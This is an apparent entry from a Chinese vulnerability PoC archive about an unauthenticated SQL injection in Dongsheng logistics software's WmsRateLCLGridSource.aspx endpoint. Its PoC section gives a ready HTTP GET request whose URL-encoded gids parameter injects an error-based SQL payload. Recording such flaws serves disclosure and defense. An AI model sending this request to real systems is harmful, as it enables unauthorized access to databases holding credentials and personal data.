---
title: 东胜物流软件 /SeaiInfoLCL/WmsRateLCLGridSource.aspx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 东胜
product: 东胜物流软件
published: '2025-11-21'
poc: Public
language: http
source: https://gobysec.net/updates#Dongsheng
biupoc_url: https://poc.biu.life/ti/34KkNgFCfKqLyy86YxHyq565EPnuoCPvcZ9Re6PFtS5VS_G6g_2UORoXyKYPVKAwuh06Z996IGmpIsEQ3GCQelb4kCAacdoVNs3rxGz1leb1EJZKlhcqHXBr0Rn2Fg6DErna_XA
references:
- https://mrxn.net/jswz/dongsheng-SeaiInfoLCL-WmsRateLCLGridSource-sqli.html
- https://www.gm7.org/archives/3876
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6AttributeAdapter.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7130
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://www.ddpoc.com/DVB-2023-5120.html
---

# 东胜物流软件 /SeaiInfoLCL/WmsRateLCLGridSource.aspx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/34KkNgFCfKqLyy86YxHyq565EPnuoCPvcZ9Re6PFtS5VS_G6g_2UORoXyKYPVKAwuh06Z996IGmpIsEQ3GCQelb4kCAacdoVNs3rxGz1leb1EJZKlhcqHXBr0Rn2Fg6DErna_XA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流软件
- **收录日期**：2025-11-21
- **PoC 状态**：Public

## 描述

东胜物流软件是青岛东胜伟业软件有限公司一款集订单管理、仓库管理、运输管理等多种功能于一体的物流管理软件。东胜物流信息管理系统 WmsRateLCLGridSource.aspx 接口存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用SQL注入漏洞获取数据库中的信息（例如，管理员后台密码、站点的用户个人信息）之外，甚至在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
GET /SeaiInfoLCL/WmsRateLCLGridSource.aspx?handle=getiswmsin&gids=%2c%32%27%29%61%6e%64%20%31%3c%40%40%56%45%52%53%49%4f%4e%2d%2d%20%2d HTTP/1.1
```

独立文件：[`pocs/2025/2025_东胜物流软件-seaiinfolcl-wmsratelclgridsource-aspx-sql-注入漏洞.http`](../../pocs/2025/2025_东胜物流软件-seaiinfolcl-wmsratelclgridsource-aspx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Dongsheng
- https://mrxn.net/jswz/dongsheng-SeaiInfoLCL-WmsRateLCLGridSource-sqli.html
- https://www.gm7.org/archives/3876
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6AttributeAdapter.aspx%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/7130
- https://itec.tsyzh.edu.cn/info/1005/1100.htm
- https://www.ddpoc.com/DVB-2023-5120.html
